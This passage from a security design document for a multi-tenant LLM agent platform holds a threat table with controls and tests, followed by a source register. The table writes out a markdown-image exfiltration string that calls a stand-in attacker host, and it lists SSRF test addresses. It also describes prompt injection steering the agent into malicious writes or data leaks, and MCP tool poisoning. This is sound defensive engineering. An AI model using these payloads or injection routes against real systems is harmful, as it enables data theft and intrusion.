| 1 | S | Forged or wrong-audience JWT accepted (alg confusion, token for another client) | Fixed `RS256`, verify `iss`/`aud`/`exp`, JWKS by `kid` | Unit tests with `alg=none`, HS256 signed with the public key, wrong `aud`, wrong `iss`, expired; all 401 |
| 2 | E | Tenant id taken from body, header or model output | Tenant only from token claims in one dependency | Integration test: token for tenant A with tenant B in body/args returns only A's data |
| 3 | I | RLS bypass: service connects as owner/superuser or a table lacks `FORCE` | `platform_app` role; forced RLS on all tables | CI query against the catalog: every table has `relrowsecurity` and `relforcerowsecurity`; role has no `rolbypassrls` and owns nothing |
| 4 | I | Tenant setting leaks across pooled connections (session `SET`, or missing transaction) | `set_config(..., true)` inside a transaction only | Concurrency test: interleaved requests for two tenants on a pool of size 1; query without setting returns zero rows |
| 5 | I | Cross-tenant thread access by guessing or replaying a `thread_id` | Server-minted ids resolved through RLS mapping table | Test: tenant B requests tenant A's thread id → 404; fuzz ids |
| 6 | T/E | Tampered checkpoint row leads to code execution on load | Patched pinned versions, type allow-list, checkpoint schema writable only by the service role | Dependency audit in CI (`pip-audit`); grant check; test that a crafted payload is rejected |
| 7 | T/E | Indirect prompt injection in a document or ticket makes the agent create a malicious ticket | Approval bound to exact action; reviewer sees code-rendered payload; delimiting | Red-team corpus of injected documents; assert no write without an approval row; assert payload shown equals payload executed |
| 8 | I | Injection causes exfiltration through markdown image/link in the answer | Strip/allow-list images and links; CSP; no auto-fetch | Test that output containing `![](http://attacker/?q=…)` is neutralised; browser test for CSP |
| 9 | I | Injection drives read tools to pull other customers' data into the reply (same tenant, wrong user scope) | Per-role field allow-lists; tool-level authorization; result caps | Tests per role; red-team prompts asking to enumerate customers |
| 10 | T | Approval replay or swap: approve action X, execute Y; reuse an approval | Hash binding, single-use consume in the write transaction, expiry | Tests: resume with altered args → rejected; double resume → one ticket; expired → rejected |
| 11 | E/S | Approver not entitled: wrong tenant, lacks role, or approves own request | Re-verify role and tenant on resume; optional four-eyes | Tests with wrong-tenant, wrong-role and self-approval tokens |
| 12 | T | Duplicate tickets from retries, double clicks or node replay | Idempotency key with unique constraint; side effect after interrupt | Fault-injection: kill the process between write and checkpoint, resume, assert one ticket; repeat the POST with the same key |
| 13 | T/E | MCP tool poisoning, rug pull or shadowing | Allow-list, definition hash pinning, namespacing, read-only, descriptions treated as untrusted | Test server that changes its description → tool disabled and alert; shadowing fixture does not alter first-party tool behaviour |
| 14 | S/E | Confused deputy / token passthrough to MCP or other services | Separate credential per server; never forward the user token; audience checks | Inspect outbound requests in tests: no user `Authorization` header leaves the service |
| 15 | I | SSRF through MCP discovery or any URL-taking path | Host allow-list, HTTPS only, block private ranges, no redirects | Tests with `169.254.169.254`, `localhost`, redirect chains → refused |
| 16 | I | Cross-tenant retrieval in RAG (wrong dataset or missing filter) | Dataset id from tenant server-side; post-check of results | Seed two tenants with canary strings; assert no cross-hit across many queries |
| 17 | D | Cost/availability exhaustion: loops, floods, giant inputs | Budgets, rate limits, step caps, input size limits, semaphore, timeouts | Load test to 429; loop fixture stops at the step cap; budget-exhausted tenant does not affect another |
| 18 | D | Upstream outage (LLM, RAGFlow, MCP) cascades; stuck streams on deploy | Timeouts, breakers, degraded mode, graceful SSE shutdown | Chaos tests: blackhole each upstream; SIGTERM during a stream → client resumes |
| 19 | R/T | Actions cannot be attributed, or the audit log is altered | Insert-only grants, hash chain, off-box head export, request ids | Test that `UPDATE`/`DELETE` on audit is denied; chain verifier detects a modified row |
| 20 | I | Secrets or PII leak via env, logs, traces, prompts or backups | File-based secrets, log redaction, no secrets in prompts, encrypted off-box backups, retention and erasure jobs | Secret scan in CI; log-capture test with seeded PII and tokens; restore test; erasure test leaves no subject rows |

Residual risks accepted in v1 (stated, not solved): prompt injection that manipulates **answer text** for a user in the same tenant; a reviewer approving a harmful action they did not read carefully; customer data sent to the LLM provider (contractual and data-processing question, not researched here); host-level compromise of the single VPS.

---

## (d) Source register

All checked 2026-12-19.

| URL | Source type | What it establishes | Why it applies | Limitations / uncertainty |
|---|---|---|---|---|
| https://genai.owasp.org/llm-top-10/ | Standards body page | The ten 2025 items and ids; a menu link to "LLM Top 10 for 2026" | Baseline risk taxonomy | Page content shown is the 2025 list |
| https://genai.owasp.org/resource/owasp-top-10-for-llm-applications-2025/ | Standards body page | 2025 list dated 2024-11-17 | Dating | — |
| https://raw.githubusercontent.com/GenAI-Security-Project/GenAI-LLM-Top10/main/README.md | Project repository | 2026 edition, published 2026-08-04, ten items with ids | Current taxonomy | README, not the PDF; changes vs 2025 not itemised |
| https://genai.owasp.org/home/resources/owasp-genai-llm-top-10-2026/ | Standards body page | Title "OWASP GenAI LLM Top 10 2026", dated 2026-08-03 | Confirms existence | One-day date discrepancy with README; no item list on page |
| https://genai.owasp.org/2025/12/09/owasp-top-10-for-agentic-applications-the-benchmark-for-agentic-security-in-the-age-of-autonomous-ai/ | Standards body announcement | ASI01–ASI10 names; reference to Threats & Mitigations v1.1 | Agentic taxonomy | ASI02 wording may differ in the PDF |
| https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/ | Standards body page | Exact title; date 2025-12-09 | Naming and date | Items not on this page |
| https://genai.owasp.org/resource/agentic-ai-threats-and-mitigations/ | Standards body page | "Agentic AI – Threats and Mitigations", v1.0, 2025-02-17 | Predecessor taxonomy | Content not read |
| https://www.nist.gov/itl/ai-risk-management-framework | Government page | Voluntary framework, four functions, a 2.0 draft released 2026-12-09 with comments due 2027-02-08 | Governance vocabulary | Draft's title rendered as "SI RMF 2.0" by the fetch tool; unconfirmed; draft not read |
| https://www.nist.gov/publications/artificial-intelligence-risk-management-framework-generative-artificial-intelligence | Government publication record | NIST AI 600-1, 2024-07-26, GenAI profile of AI RMF 1.0, voluntary | GenAI risk checklist | Abstract only; risk list not verified |
| https://arxiv.org/abs/2510.09023 | Preprint (USENIX Security '26) | Adaptive attacks break 12 defences, >90% success for most | Why detectors are not a boundary | Search summary; PDF not read |
| https://arxiv.org/abs/2506.08837 | Preprint | Title, authors, dates of the design-patterns paper | Architecture patterns | Abstract only |
| https://simonwillison.net/2025/Jun/13/prompt-injection-design-patterns/ | Expert blog (secondary) | Six pattern names and the core principle | Readable summary | Secondary to the paper |
| https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/ | Expert blog | Lethal trifecta definition; 95% is failing | Risk model | Opinion piece |
| https://arxiv.org/abs/2503.18813 | Preprint (Google DeepMind) | CaMeL design and 77% vs 84% AgentDojo | Shows cost of provable defences | Not proposed for v1; abstract only |
| https://arxiv.org/abs/2403.14720 | Preprint (Microsoft) | Spotlighting; >50% → <2% | Delimiting control | Non-adaptive evaluation, 2024 models |
| https://ai.meta.com/blog/practical-ai-agent-security/ | Vendor engineering blog | Agents Rule of Two, 2025-10-31 | Justifies mandatory approval | Heuristic, not a proof |
| https://www.anthropic.com/research/prompt-injection-defenses | Vendor research post | "No browser agent is immune"; ~1% residual; layers | Residual-risk evidence | Browser-agent setting, vendor's own evaluation |
| https://openai.com/index/designing-agents-to-resist-prompt-injection/ | Vendor post | Constrain impact; source–sink; confirm before sending | Egress and approval design | Summary-level read |
| https://developers.openai.com/api/docs/guides/agent-builder-safety | Vendor docs | Structured outputs, approvals, untrusted data must not drive behaviour | Corroboration | Via search summary; product being retired |
| https://arxiv.org/abs/2509.10540 | Preprint (case study) | EchoLeak CVE-2025-32711: markdown image exfiltration, classifier bypass | Real incident for egress control | Via search summary; original vendor write-up not read |
| https://huggingface.co/meta-llama/Llama-Prompt-Guard-2-86M | Model card | Sizes, licence, 512-token window, metrics, stated limits | Detector option | Vendor-reported metrics; licence not legally reviewed |
| https://github.com/protectai/llm-guard | Repository | Archived 2026-07-09, unmaintained | Rules it out | — |
| https://presidio.dataprivacystack.org/installation/ | Project docs | Presidio moved to Data Privacy Stack; install, Python 3.11–3.14, images, engines | PII option | No size figures; transition page not read |
| https://modelcontextprotocol.io/specification/2026-07-28/basic/security_best_practices | Specification | Confused deputy, token passthrough, SSRF, state-handle hijacking, scope minimisation, MUST/SHOULD text | MCP client controls | Mostly OAuth/server-side; does not cover tool poisoning |
| https://modelcontextprotocol.io/specification/2026-07-28/server/tools | Specification | Human-in-the-loop SHOULD; annotations untrusted; client SHOULDs; name collisions | MCP client controls | Whether 2026-07-28 is the newest dated version beyond `draft` not independently confirmed |
| https://invariantlabs.ai/blog/mcp-security-notification-tool-poisoning-attacks | Security research blog | Tool poisoning, rug pull, shadowing, 2025-04-01 | MCP threat definitions | Vendor with a product interest |
| https://www.postgresql.org/docs/current/ddl-rowsecurity.html | Official docs (PG 19) | FORCE RLS, BYPASSRLS, default-deny, covert channels, TRUNCATE | Tenant isolation | — |
| https://www.postgresql.org/docs/current/functions-admin.html | Official docs | `current_setting(…, missing_ok)`, `set_config(…, is_local)` | Tenant setting semantics | — |
| https://www.pgbouncer.org/features.html | Official docs | Session `SET` unsupported in transaction pooling; prepared statements | Pooling pitfalls | `SET LOCAL` not mentioned explicitly |
| https://raw.githubusercontent.com/langchain-ai/langgraph/main/libs/checkpoint-postgres/langgraph/checkpoint/postgres/base.py | Source code | Checkpoint tables, keys, no `tenant_id`, concurrent index migrations | Core of Q5 | `main` branch, not the tagged 3.3.0 file |
| https://docs.langchain.com/oss/python/langgraph/interrupts | Official docs | Node re-runs on resume; idempotency; index-based matching; no bare try/except | Approval and replay design | — |
| https://docs.langchain.com/oss/python/langgraph/persistence | Official docs | `thread_id` < 255 chars; checkpoint growth | Thread ids, pruning | Encryption and durability modes not found here |
| https://nvd.nist.gov/vuln/detail/CVE-2025-64439 | Vulnerability database | JsonPlusSerializer RCE, fixed in langgraph-checkpoint 3.0.0 | Checkpoint integrity | Via search summary; CVSS varies by source |
| https://advisories.gitlab.com/pypi/langgraph-checkpoint/CVE-2026-48775/ | Advisory database | Second deserialization issue, 2026 | Same | Via search summary; patched version unknown |
| https://datatracker.ietf.org/doc/draft-ietf-httpapi-idempotency-key-header/ | IETF datatracker | Draft -09, 2026-11-21, expires 2027-05-25, not an RFC | Idempotency header status | Draft may change |
| https://pypi.org/pypi/<package>/json | Package index API | Versions and dates in the Q7 table | Maintenance status | Release recency is a proxy for maintenance |
| https://github.com/laurentS/slowapi | Repository | 57 open issues, 67 open PRs, limitations | Rate-limit choice | Commit dates not visible |
| https://github.com/mpdavis/python-jose | Repository | 99 open issues, 31 open PRs, no notice | JWT library choice | No explicit unmaintained statement |
| https://fastapi.tiangolo.com/tutorial/security/oauth2-jwt/ | Official docs | FastAPI tutorial uses PyJWT and pwdlib | JWT library choice | Tutorial covers self-issued tokens, not Keycloak |
| https://www.keycloak.org/docs/latest/server_admin/index.html | Official docs | Version 26.8.3; an "Audience support" section exists | Audience checks | Section text not read (page truncated) |
| https://github.com/sysid/sse-starlette | Repository README | Shutdown, ping, `send_timeout` parameters | SSE shutdown | 4.0 released days ago |
| https://docs.docker.com/compose/how-tos/use-secrets/ | Official docs | Secrets as files in `/run/secrets`, per-service grant, rationale | Secrets handling | Silent on at-rest encryption |
| https://gdpr-info.eu/art-17-gdpr/ | Unofficial reproduction of the regulation | Art. 17(1) and 17(3)(b),(e) | Erasure vs audit | Not EUR-Lex; not legal advice |
| https://pgbackrest.org/news.html | Project site | 2026 unmaintained notice, rescue, 2.60.1 on 2026-11-16 | Backup tool choice | Long-term funding unknown |

**Fetch problems and gaps.** `microsoft.github.io/presidio` redirects twice (now `presidio.dataprivacystack.org`). The Keycloak admin guide was truncated before the audience section. The LangGraph durable-execution page did not contain the durability/determinism material expected. The NIST 2.0 draft, NIST AI 600-1 PDF, OWASP PDFs, the "Attacker Moves Second" PDF, the Aim Labs EchoLeak write-up, WAL-G, SOPS/age and RAGFlow's security documentation were not read. The MCP spec pages carry a header addressed to automated agents asking them to use the site's search endpoint; it was ignored.
